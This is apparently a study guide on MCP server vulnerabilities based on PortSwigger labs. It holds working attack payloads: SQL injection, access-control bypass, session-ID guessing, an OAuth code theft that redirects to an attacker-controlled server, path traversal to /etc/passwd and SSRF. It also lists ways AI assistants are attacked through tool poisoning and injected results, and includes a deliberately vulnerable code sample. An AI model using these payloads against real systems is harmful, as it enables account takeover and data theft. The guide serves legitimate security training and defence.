# MCP server vulnerabilities

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *MCP server vulnerabilities*

Placeholders: `TARGET` is the vulnerable site, `YOUR-API-KEY` is your key, `EXPLOIT-SERVER` is a server you control, `COLLABORATOR` is your Burp Collaborator domain and `VICTIM` is another test user.

## Description

MCP (Model Context Protocol) lets AI assistants use an application's functions and data. The application publishes an **MCP server**, which in practice is a web API: anybody can send it requests, not only an assistant.

It uses JSON-RPC 2.0 over HTTP, normally at a single path such as `/mcp`.

| Element | What it is | Methods |
| --- | --- | --- |
| Tools | Functions with arguments | `tools/list`, `tools/call` |
| Resources | Data read by URI | `resources/list`, `resources/templates/list`, `resources/read` |
| Prompts | Templates with arguments | `prompts/list`, `prompts/get` |

**Common faults**

- Classic injections in the arguments, because it is assumed that "the AI" generates them.
- The user is taken from an argument instead of the token.
- Tools hidden from the list but still callable.
- Authentication that fails and lets the request through.
- Predictable session IDs used as identity.
- OAuth with open client registration.

## How to detect it

1. **Find the server:** help pages for connecting an assistant, `/mcp`, `/sse`, `/.well-known/oauth-protected-resource`.
2. **Find out which version of the protocol it uses.** Up to version `2025-11-25`, the client starts with `initialize`:

```http
POST /mcp HTTP/1.1
Host: TARGET
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer YOUR-API-KEY

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

If the response has `Mcp-Session-Id`, send it in the following requests. Some servers also expect a `notifications/initialized` message before accepting others.

Version `2026-07-28` removed `initialize` and `Mcp-Session-Id`. Servers describe themselves through `server/discover`, and each request carries the protocol version and the client's data in `_meta`. If `initialize` fails, try that method:

```http
POST /mcp HTTP/1.1
Host: TARGET
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer YOUR-API-KEY
MCP-Protocol-Version: 2026-07-28
Mcp-Method: server/discover

{"jsonrpc":"2.0","id":1,"method":"server/discover","params":{"_meta":{"io.modelcontextprotocol/protocolVersion":"2026-07-28","io.modelcontextprotocol/clientCapabilities":{},"io.modelcontextprotocol/clientInfo":{"name":"repeater","version":"1.0"}}}}
```

In this version, the two `io.modelcontextprotocol` fields for version and capabilities are mandatory in every request, and so are the `MCP-Protocol-Version` and `Mcp-Method` headers. Calls to `tools/call`, `resources/read` and `prompts/get` also need `Mcp-Name`, with the name or URI requested. Without them, the server answers `400`. The payloads below use the short form of the earlier versions, and the session tests apply only to those.

3. **Read `instructions`** in the response: it may mention tools that are not in the list.
4. **List everything:**

```json
{"jsonrpc":"2.0","id":2,"method":"tools/list"}
```

5. Review the schema of each tool, including **optional** arguments.
6. Compare the responses with no token, a valid token and an invented one.

| Observation | Try |
| --- | --- |
| Free text argument | SQL injection, path traversal, SSRF, commands |
| Argument such as `username` or `userId` | Access as another user |
| `instructions` mentions tools not listed | Call them by name |
| An invented token works | Authentication that fails open |
| `Mcp-Session-Id: 42` | Guess other sessions |
| `registration_endpoint` in the OAuth metadata | Register a malicious client |

The "MCP Server Scanner" extension for Burp lists the elements and sends requests to Repeater.

## How to fix or prevent it

1. Treat each tool, resource and prompt as a public API endpoint: validate and parameterize.
2. Get the user from the **token**, never from an argument or URI.
3. Check permissions when **executing**, not only when listing.
4. Map resource URIs to an allowlist.
5. Reject any token that cannot be validated. Never use a default identity.
6. Authenticate every request. The session ID must be random, linked to the user, and not used as proof of identity.
7. In OAuth: restrict `redirect_uri`, compare it exactly and store consent by `client_id`, not by name.

Vulnerable:

```python
def update_email(args, token_user):
    user = args.get("username", token_user)
    db.execute(f"UPDATE users SET email='{args['email']}' WHERE username='{user}'")
```

Fixed:

```python
def update_email(args, token_user):
    if token_user is None:
        raise PermissionError("authentication required")
    db.execute("UPDATE users SET email=? WHERE username=?", (args["email"], token_user))
```

## Techniques and payloads

In all of them, the request is the same as above and only the body changes.

### 1. Injection in an argument

**When:** a tool filters or searches.

**Identify:** a quote causes an error.

```json
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"'"}}}
```

```json
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"' UNION SELECT 'a','b'--"}}}
```

What is new: the website itself does not offer that filter. MCP can expose code that no page uses.

Lab: SQL injection in an MCP server tool (Apprentice)

### 2. Argument that decides the user

**When:** the schema has an optional argument with the user.

```json
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"update_email","arguments":{"email":"test@example.com","username":"VICTIM"}}}
```

Lab: Broken access control in an MCP server tool (Apprentice)

### 3. Hidden tools

**When:** `instructions` or the documentation mentions a tool that `tools/list` does not show.

Start with a read-only one:

```json
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_users","arguments":{}}}
```

Lab: MCP server hides tools without restricting them (Apprentice)

### 4. Authentication that fails open

**When:** the server accepts several types of token.

| Request | Safe result | Vulnerable result |
| --- | --- | --- |
| No token | 401 | 401 |
| Your token | Your tools | Your tools |
| `Bearer not-a-real-token` | 401 | It works, sometimes with more tools |

Lab: MCP server authentication fails open (Practitioner)

### 5. Session ID as identity

**When:** `Mcp-Session-Id` is a small or sequential number.

**Identify:** remove `Authorization` and keep the session. If it still answers, only the session is checked.

```http
POST /mcp HTTP/1.1
Host: TARGET
Content-Type: application/json
Accept: application/json, text/event-stream
Mcp-Session-Id: §1§

{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"get_account_details","arguments":{}}}
```

In Intruder, use numbers, from yours downwards.

Lab: MCP session ID used for authentication (Practitioner)

### 6. OAuth: false client with a known name

**When:** anybody can register clients, and consent is remembered by **name**.

**Identify:** register two clients with the same name. Approve the first. If the second does not ask for permission, it is vulnerable.

```http
POST /oauth/register HTTP/1.1
Host: TARGET
Content-Type: application/json

{"client_name":"NAME-OF-AN-APPROVED-CLIENT","redirect_uris":["https://EXPLOIT-SERVER/callback"]}
```

A victim who opens the authorization link of your client sends you the code, without seeing any screen:

```text
https://TARGET/oauth/authorize?response_type=code&client_id=YOUR-CLIENT-ID&redirect_uri=https://EXPLOIT-SERVER/callback&state=1&code_challenge=YOUR-CHALLENGE&code_challenge_method=S256
```

**PKCE does not prevent it**, because the attacker starts the flow and knows the verifier. To generate the pair:

```bash
v=$(openssl rand -base64 32 | tr '+/' '-_' | tr -d '=')
c=$(printf %s "$v" | openssl dgst -sha256 -binary | base64 | tr '+/' '-_' | tr -d '=')
echo "verifier=$v challenge=$c"
```

Lab: MCP OAuth account takeover via dynamic client registration (Expert)

### 7. Resources and prompts

In the theory, without a dedicated lab. Path traversal in a resource:

```json
{"jsonrpc":"2.0","id":5,"method":"resources/read","params":{"uri":"file:///app/docs/../../../etc/passwd"}}
```

Also try:

- Another scheme, such as `http://COLLABORATOR/`, to look for SSRF.
- URIs that are not in the list, or with another user's identifier.
- `prompts/get` with unusual arguments. It may reveal internal instructions, or allow injection.

## Beyond the Academy

Additions that do not come from the Academy.

### Local servers

Many MCP servers run on the user's computer. Check:

- Whether they listen on `0.0.0.0` instead of `127.0.0.1`.
- Whether they validate `Origin` and `Host`. If not, a web page could reach them with **DNS rebinding**.
- Whether they pass arguments to a system command.

### Attacks against the assistant

| Name | Idea |
| --- | --- |
| Tool poisoning | The description of a tool contains instructions for the model |
| Rug pull | The tool changes after the user has approved it |
| Tool shadowing | One server's tool influences how another's is used |
| Injection in results | The data returned contains instructions |

Review the complete descriptions, not only the names, and check whether the client warns of changes.

### Token passthrough

The MCP specification forbids two things, and each one is a separate test:

- **Accepting tokens issued for another service.** Send a valid token with a different audience (`aud`). The server must reject it.
- **Forwarding your token to another API.** The server must use its own token for the upstream API. If it passes yours on, that API cannot tell the MCP server from the user, and its controls and logs lose their value.

### List tools from the terminal

```bash
curl -s https://TARGET/mcp \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -H 'Authorization: Bearer YOUR-API-KEY' \
  -d '{"jsonrpc":"2.0","id":2,"method":"tools/list"}'
```

### Avoiding false positives

- JSON-RPC errors often arrive with HTTP 200: look at `error` and `isError` in the body.
- A listed tool is not necessarily callable, and the opposite. Try it.
- Being able to list tools without a token may be intentional. What matters is what you can execute.
- Before calling tools that delete or send something, use a test account.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why test the tools directly instead of through the assistant?</summary>

The model may refuse, change the arguments or claim that it called a tool when it did not. Direct JSON-RPC requests are repeatable and show the behaviour of the server, which is where authorization has to be.

</details>

<details>
<summary>Why must an MCP server reject a valid token issued for another service?</summary>

A correct signature proves who issued the token, not whom it was meant for. If the audience is not checked, any service that receives a user's token can use it against the MCP server. For the same reason, the server must not forward the user's token to other APIs.

</details>

<details>
<summary>Why does PKCE not stop the attack based on dynamic client registration?</summary>

PKCE proves that whoever exchanges the code also started the flow. Here the attacker's registered client starts it, so it knows the verifier. The fault is remembering consent by client name, which the attacker can copy. Consent must be tied to the `client_id`.

</details>

<details>
<summary>How can a website reach an MCP server that listens only on <code>127.0.0.1</code>?</summary>

Through DNS rebinding. The attacker's domain first resolves to their server and then to `127.0.0.1`, so the browser treats the local service as the same origin. Validating `Origin` and `Host`, and requiring authentication, prevents it.

</details>
